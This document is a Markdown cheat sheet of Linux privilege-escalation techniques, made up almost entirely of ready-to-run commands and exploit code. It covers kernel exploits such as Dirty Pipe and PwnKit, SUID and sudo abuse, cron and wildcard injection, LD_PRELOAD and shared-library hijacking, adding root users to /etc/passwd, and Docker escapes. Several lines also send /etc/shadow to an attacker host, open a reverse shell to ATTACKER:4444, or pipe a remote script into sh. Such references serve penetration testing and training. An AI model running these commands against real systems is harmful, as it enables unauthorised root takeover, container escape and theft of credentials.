# Linux Privilege Escalation

## Summary

Linux privilege escalation exploits misconfigurations, vulnerable software, and weak permissions to elevate from a low-privilege user to root. The attack surface includes kernel vulnerabilities, SUID/SGID binaries, sudo misconfigurations, cron jobs, capabilities, NFS shares, Docker misconfigurations, and more.

## Tools

| Tool | Description | Usage |
|------|-------------|-------|
| [LinPEAS](https://github.com/carlospolop/PEASS-ng) | Comprehensive enumeration script | `curl -L https://github.com/peass-ng/PEASS-ng/releases/latest/download/linpeas.sh \| sh` |
| [linux-exploit-suggester](https://github.com/mzet-/linux-exploit-suggester) | Suggests kernel exploits based on version | `./linux-exploit-suggester.sh` |
| [linux-exploit-suggester2](https://github.com/jondonas/linux-exploit-suggester-2) | Perl-based kernel exploit finder | `perl linux-exploit-suggester-2.pl` |
| [pspy](https://github.com/DominicBreuker/pspy) | Monitor processes without root | `./pspy64 -pf -i 1000` |
| [LinEnum](https://github.com/rebootuser/LinEnum) | Local enumeration & priv esc checks | `./LinEnum.sh -t -k password` |
| [GTFOBins](https://gtfobins.github.io/) | Curated list of Unix binaries for exploitation | Web reference |
| [unix-privesc-check](https://pentestmonkey.net/tools/audit/unix-privesc-check) | Finds misconfigurations | `./unix-privesc-check standard` |

## Kernel Exploits

### Enumeration

```bash
# Get kernel version
uname -a
cat /proc/version
cat /etc/os-release

# Search for exploits
searchsploit linux kernel $(uname -r | cut -d'-' -f1)
```

### Dirty COW (CVE-2016-5195) — Linux Kernel < 4.8.3

Race condition in copy-on-write mechanism allowing write access to read-only memory mappings.

```bash
# Compile
gcc -pthread dirty.c -o dirty -lcrypt
# Run — overwrites /etc/passwd
./dirty newpassword
# Alternative: PTRACE_POKEDATA variant
gcc -pthread dirtyc0w.c -o dirtyc0w
./dirtyc0w /etc/passwd "root::0:0:root:/root:/bin/bash"
```

### Dirty Pipe (CVE-2022-0847) — Linux Kernel 5.8 - 5.16.11

Overwrite data in arbitrary read-only files by abusing pipe page cache.

```bash
gcc exploit.c -o exploit
# Overwrite /etc/passwd to add root user
./exploit /etc/passwd 1 "aaaa::0:0:root:/root:/bin/bash\n"
# Or overwrite a SUID binary
./exploit /usr/bin/su
```

### PwnKit (CVE-2021-4034) — Polkit pkexec

Memory corruption in pkexec allows local privilege escalation on nearly all Linux distros.

```bash
# One-liner (curl variant)
curl -fsSL https://raw.githubusercontent.com/ly4k/PwnKit/main/PwnKit -o PwnKit
chmod +x PwnKit
./PwnKit

# Python variant
python3 CVE-2021-4034.py

# C variant
gcc cve-2021-4034.c -o pwnkit
./pwnkit
```

### GameOver(lay) (CVE-2023-2640 & CVE-2023-32629) — Ubuntu Kernels

```bash
unshare -rm sh -c "mkdir l u w m && cp /u*/b*/p]*/teleport l/;
setcap cap_setuid+eip l/mount;mount --bind /bin /bin;
mount -t overlay overlay -o rw,lowerdir=l,upperdir=u,workdir=w m && touch m/*;" && u/teleport -action=exec -login=root -command=/bin/bash
```

### Other Notable Kernel Exploits

| CVE | Kernel Version | Name |
|-----|---------------|------|
| CVE-2017-16995 | 4.4 - 4.14 | eBPF verifier |
| CVE-2021-3156 | Sudo < 1.9.5p2 | Baron Samedit (heap overflow in sudoedit) |
| CVE-2022-2588 | 5.x | Dirty Cred |
| CVE-2023-0386 | 5.11 - 6.2 | OverlayFS |
| CVE-2024-1086 | 5.14 - 6.6 | nf_tables use-after-free |

## SUID / SGID Abuse

### Enumeration

```bash
# Find SUID binaries
find / -perm -4000 -type f 2>/dev/null
find / -perm -u=s -type f 2>/dev/null

# Find SGID binaries
find / -perm -2000 -type f 2>/dev/null

# Find both
find / -perm /6000 -type f 2>/dev/null

# Compare against known defaults
find / -perm -4000 -type f 2>/dev/null | xargs ls -la
```

### Common SUID Exploits (GTFOBins)

```bash
# find
find . -exec /bin/sh -p \; -quit

# vim
vim -c ':!/bin/sh'

# python
python -c 'import os; os.execl("/bin/sh", "sh", "-p")'
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# nmap (old versions with --interactive)
nmap --interactive
!sh

# nmap (newer — write script)
TF=$(mktemp)
echo 'os.execute("/bin/sh")' > $TF
nmap --script=$TF

# bash
bash -p

# env
env /bin/sh -p

# cp — copy /etc/passwd, modify, copy back
cp /etc/passwd /tmp/passwd.bak
# edit to add root user, then:
cp /tmp/passwd.bak /etc/passwd

# less / more
less /etc/shadow
!/bin/sh

# nano
nano /etc/passwd
# add: hacker:$1$hacker$TzyKlv0/R/c28R.GAeLw.1:0:0::/root:/bin/bash

# pkexec (pre-PwnKit, if SUID)
pkexec /bin/sh

# aria2c — overwrite files
aria2c -d /etc -o passwd "http://attacker/passwd"

# systemctl
TF=$(mktemp).service
echo '[Service]
Type=oneshot
ExecStart=/bin/bash -c "id > /tmp/pwned"
[Install]
WantedBy=multi-user.target' > $TF
systemctl link $TF
systemctl enable --now $TF
```

### Custom SUID Binary Exploitation

```bash
# Check if a custom SUID binary calls system() or other functions without full paths
strings /usr/local/bin/custom-suid
ltrace /usr/local/bin/custom-suid
strace /usr/local/bin/custom-suid
```

## Sudo Misconfigurations

### Enumeration

```bash
sudo -l
# Look for NOPASSWD entries, wildcards, env_keep, specific binaries
```

### NOPASSWD Exploitation

```bash
# (ALL) NOPASSWD: /usr/bin/find
sudo find / -exec /bin/bash \; -quit

# (ALL) NOPASSWD: /usr/bin/vim
sudo vim -c '!bash'

# (ALL) NOPASSWD: /usr/bin/awk
sudo awk 'BEGIN {system("/bin/bash")}'

# (ALL) NOPASSWD: /usr/bin/perl
sudo perl -e 'exec "/bin/bash";'

# (ALL) NOPASSWD: /usr/bin/python3
sudo python3 -c 'import pty;pty.spawn("/bin/bash")'

# (ALL) NOPASSWD: /usr/bin/ruby
sudo ruby -e 'exec "/bin/bash"'

# (ALL) NOPASSWD: /usr/bin/less
sudo less /etc/shadow
!/bin/bash

# (ALL) NOPASSWD: /usr/bin/man
sudo man man
!/bin/bash

# (ALL) NOPASSWD: /usr/bin/ftp
sudo ftp
!bash

# (ALL) NOPASSWD: /usr/bin/zip
sudo zip /tmp/x.zip /tmp/x -T --unzip-command="sh -c /bin/bash"

# (ALL) NOPASSWD: /usr/bin/tar
sudo tar cf /dev/null testfile --checkpoint=1 --checkpoint-action=exec=/bin/bash

# (ALL) NOPASSWD: /usr/bin/apache2
sudo apache2 -f /etc/shadow
# Leaks first line of shadow file in error message

# (ALL) NOPASSWD: /usr/bin/wget
sudo wget --post-file=/etc/shadow http://attacker:8080/

# (ALL) NOPASSWD: /usr/bin/env
sudo env /bin/bash

# (ALL) NOPASSWD: /usr/bin/tee
echo "hacker::0:0::/root:/bin/bash" | sudo tee -a /etc/passwd

# (ALL) NOPASSWD: /usr/bin/git
sudo git -p help config
!/bin/bash

# (ALL) NOPASSWD: /usr/bin/ssh
sudo ssh -o ProxyCommand=';bash 0<&2 1>&2' x

# (ALL) NOPASSWD: /usr/bin/tmux
sudo tmux

# (ALL) NOPASSWD: /usr/bin/docker
sudo docker run -v /:/mnt --rm -it alpine chroot /mnt bash
```

### LD_PRELOAD

If `env_keep` includes `LD_PRELOAD`:

```c
// shell.c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setresuid(0,0,0);
    system("/bin/bash -p");
}
```

```bash
gcc -fPIC -shared -nostartfiles -o /tmp/shell.so shell.c
sudo LD_PRELOAD=/tmp/shell.so <allowed_command>
```

### LD_LIBRARY_PATH

If `env_keep` includes `LD_LIBRARY_PATH`:

```bash
# Find shared libraries used by allowed sudo binary
ldd /usr/bin/allowed_binary
# Create malicious library
gcc -fPIC -shared -o /tmp/libfoo.so.1 shell.c
sudo LD_LIBRARY_PATH=/tmp allowed_binary
```

### Sudoedit / sudo -e (CVE-2023-22809)

Sudo versions 1.8.0 - 1.9.12p1: arbitrary file edit via EDITOR environment variable.

```bash
# Check sudo version
sudo --version
# Exploit: edit /etc/sudoers via allowed sudoedit on another file
EDITOR="vim -- /etc/sudoers" sudoedit /etc/allowed_file
```

### Wildcard Exploitation in Sudo Rules

```bash
# (ALL) NOPASSWD: /usr/bin/python3 /opt/scripts/*.py
# Create symlink or use path traversal
sudo /usr/bin/python3 /opt/scripts/../../../tmp/evil.py
```

## Cron Job Exploitation

### Enumeration

```bash
# System cron
cat /etc/crontab
ls -la /etc/cron.*
cat /etc/cron.d/*

# User crons
crontab -l
ls -la /var/spool/cron/crontabs/

# Monitor for cron activity
# Use pspy to watch for processes spawned by cron
./pspy64

# Check writable cron files
find /etc/cron* -writable 2>/dev/null
```

### Writable Cron Script

```bash
# If /opt/backup.sh runs as root and is world-writable
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' >> /opt/backup.sh
# Wait for cron to run, then:
/tmp/rootbash -p
```

### PATH Exploitation in Cron

```bash
# If crontab has PATH=/home/user:/usr/local/bin:/usr/bin
# And cron runs "backup.sh" without full path
echo '#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > /home/user/backup.sh
chmod +x /home/user/backup.sh
```

### Wildcard Injection in Cron (tar)

```bash
# If cron runs: tar czf /tmp/backup.tar.gz *
# In the directory being backed up:
echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > shell.sh
chmod +x shell.sh
touch "./--checkpoint=1"
touch "./--checkpoint-action=exec=sh shell.sh"
```

## Writable /etc/passwd

```bash
# Check permissions
ls -la /etc/passwd

# Generate password hash
openssl passwd -1 -salt hacker password123
# Output: $1$hacker$6luIRwdGpBvXdP.GMwcZp/

# Add root user
echo 'hacker:$1$hacker$6luIRwdGpBvXdP.GMwcZp/:0:0::/root:/bin/bash' >> /etc/passwd
su hacker
# Password: password123

# Or remove root password (if writable)
# Change root:x:0:0:... to root::0:0:...
sed -i 's/^root:x:/root::/' /etc/passwd
su root
```

## Capabilities Abuse

### Enumeration

```bash
# Find binaries with capabilities
getcap -r / 2>/dev/null
```

### cap_setuid

```bash
# python3 with cap_setuid+ep
python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'

# perl with cap_setuid+ep
perl -e 'use POSIX qw(setuid); POSIX::setuid(0); exec "/bin/bash";'

# node with cap_setuid+ep
node -e 'process.setuid(0); require("child_process").spawn("/bin/bash", {stdio: [0,1,2]})'
```

### cap_dac_read_search

```bash
# tar with cap_dac_read_search — read any file
tar czf /tmp/shadow.tar.gz /etc/shadow
tar xzf /tmp/shadow.tar.gz -C /tmp/
cat /tmp/etc/shadow
```

### cap_sys_admin

```bash
# Mount the host filesystem (container escape)
mkdir /tmp/host
mount /dev/sda1 /tmp/host
cat /tmp/host/etc/shadow
```

### cap_net_raw

```bash
# Packet sniffing
python3 -c "
from scapy.all import *
sniff(filter='tcp port 80', prn=lambda x: x.show(), count=10)
"
```

## NFS no_root_squash

### Enumeration

```bash
# From attacking machine
showmount -e target_ip
cat /etc/exports  # On target if accessible
# Look for no_root_squash
```

### Exploitation

```bash
# On attacker machine (as root)
mkdir /tmp/nfs
mount -t nfs target_ip:/share /tmp/nfs

# Create SUID binary
cat > /tmp/nfs/shell.c << 'EOF'
#include <unistd.h>
int main() {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
    return 0;
}
EOF

gcc /tmp/nfs/shell.c -o /tmp/nfs/shell
chmod u+s /tmp/nfs/shell

# On target machine
/share/shell
```

## Docker Breakout

### Detect Docker Environment

```bash
# Check if inside Docker
cat /proc/1/cgroup | grep docker
ls -la /.dockerenv
hostname  # Random hex string = likely container
```

### Privileged Container Escape

```bash
# If container is --privileged
mkdir /tmp/host
mount /dev/sda1 /tmp/host
# Full host filesystem at /tmp/host

# Or via cgroup release_agent
d=$(dirname $(ls -x /s*/fs/c*/*/r* | head -n1))
mkdir -p $d/x
echo 1 > $d/x/notify_on_release
host_path=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$host_path/cmd" > $d/release_agent
echo '#!/bin/sh
cat /etc/shadow > /output' > /cmd
chmod a+x /cmd
sh -c "echo \$\$ > $d/x/cgroup.procs"
cat /output
```

### Docker Socket Mount Escape

```bash
# If /var/run/docker.sock is mounted
docker run -v /:/mnt --rm -it alpine chroot /mnt bash

# Without docker binary — use curl
curl -s --unix-socket /var/run/docker.sock http://localhost/images/json
curl -s --unix-socket /var/run/docker.sock -X POST \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine","Cmd":["/bin/sh"],"Binds":["/:/mnt"],"Privileged":true}' \
  http://localhost/containers/create
```

### Docker Group Privilege Escalation

```bash
# If current user is in docker group
id | grep docker
docker run -v /:/mnt --rm -it alpine chroot /mnt bash
```

## Wildcard Injection

### tar

```bash
# If a script runs: tar czf backup.tar.gz *
echo 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1' > shell.sh
touch "./--checkpoint=1"
touch "./--checkpoint-action=exec=bash shell.sh"
```

### chown

```bash
# If a script runs: chown user:user *
touch "./--reference=/etc/passwd"
# Changes ownership to match /etc/passwd owner (root)
```

### rsync

```bash
# If a script runs: rsync -a * /backup/
touch "./\-e sh shell.sh"
```

## PATH Hijacking

```bash
# Find scripts that call commands without full paths
strings /usr/local/bin/suid-binary | grep -v '/'
# If it calls "service" without /usr/sbin/service:

echo '#!/bin/bash
/bin/bash -p' > /tmp/service
chmod +x /tmp/service
export PATH=/tmp:$PATH
/usr/local/bin/suid-binary
```

## Library Hijacking (LD_LIBRARY_PATH / RPATH)

```bash
# Check binary's library dependencies
ldd /usr/local/bin/target-binary
readelf -d /usr/local/bin/target-binary | grep -i rpath

# If RPATH points to writable directory
# Create malicious shared library
gcc -fPIC -shared -o /writable/path/libfoo.so evil.c
# Run the binary — it loads our library
/usr/local/bin/target-binary
```

## Systemd Timer / Service Abuse

```bash
# Find writable service files
find /etc/systemd /lib/systemd /usr/lib/systemd -writable 2>/dev/null

# Find writable ExecStart binaries
systemctl list-units --type=service --all | awk '{print $1}' | while read svc; do
    systemctl cat "$svc" 2>/dev/null | grep ExecStart | grep -oP '(?<==).*' | while read bin; do
        [ -w "$(echo $bin | awk '{print $1}')" ] && echo "WRITABLE: $svc -> $bin"
    done
done

# If a timer runs a writable script
echo '#!/bin/bash
cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > /writable/script.sh
# Wait for timer, then:
/tmp/rootbash -p
```

## D-Bus Exploitation

```bash
# Enumerate D-Bus services
busctl list
busctl tree org.freedesktop.PolicyKit1

# Check for exploitable interfaces
busctl introspect org.freedesktop.PolicyKit1 /org/freedesktop/PolicyKit1/Authority

# Example: Polkit D-Bus exploit
dbus-send --system --dest=org.freedesktop.Accounts --type=method_call \
  --print-reply /org/freedesktop/Accounts/User1000 \
  org.freedesktop.Accounts.User.SetPassword string:'$6$salt$hash' string:''
```

## Shared Object Injection

```bash
# Find binaries with missing shared objects
strace /usr/local/bin/suid-binary 2>&1 | grep "No such file"
# If it tries to load from a writable path:
# open("/home/user/.config/libcustom.so", ...) = -1 ENOENT

cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject() {
    setuid(0);
    setgid(0);
    system("/bin/bash -p");
}
EOF

gcc -shared -fPIC -o /home/user/.config/libcustom.so /tmp/evil.c
/usr/local/bin/suid-binary
```

## Writable /etc/shadow (Rare)

```bash
ls -la /etc/shadow
# If writable, generate a new hash and replace root's
mkpasswd -m sha-512 newpassword
# Replace the hash in /etc/shadow for root
```

## Sensitive File Discovery

```bash
# SSH keys
find / -name "id_rsa" -o -name "id_ed25519" -o -name "authorized_keys" 2>/dev/null
find / -name "*.pem" -o -name "*.key" 2>/dev/null

# Configuration files with credentials
find / -name "*.conf" -o -name "*.config" -o -name "*.cfg" 2>/dev/null | xargs grep -li "password\|passwd\|pass\|secret\|key\|token" 2>/dev/null

# History files
cat ~/.bash_history
cat ~/.mysql_history
cat ~/.nano_history

# Backup files
find / -name "*.bak" -o -name "*.old" -o -name "*.backup" 2>/dev/null
```

## References

- [GTFOBins](https://gtfobins.github.io/)
- [PayloadsAllTheThings - Linux PrivEsc](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Linux%20-%20Privilege%20Escalation.md)
- [HackTricks - Linux PrivEsc](https://book.hacktricks.wiki/en/linux-hardening/privilege-escalation/index.html)
- [PEASS-ng](https://github.com/carlospolop/PEASS-ng)
- [Linux Exploit Suggester](https://github.com/mzet-/linux-exploit-suggester)
- [Dirty Pipe Explanation](https://dirtypipe.cm4all.com/)
- [PwnKit Details](https://blog.qualys.com/vulnerabilities-threat-research/2022/01/25/pwnkit-local-privilege-escalation-vulnerability-discovered-in-polkits-pkexec-cve-2021-4034)
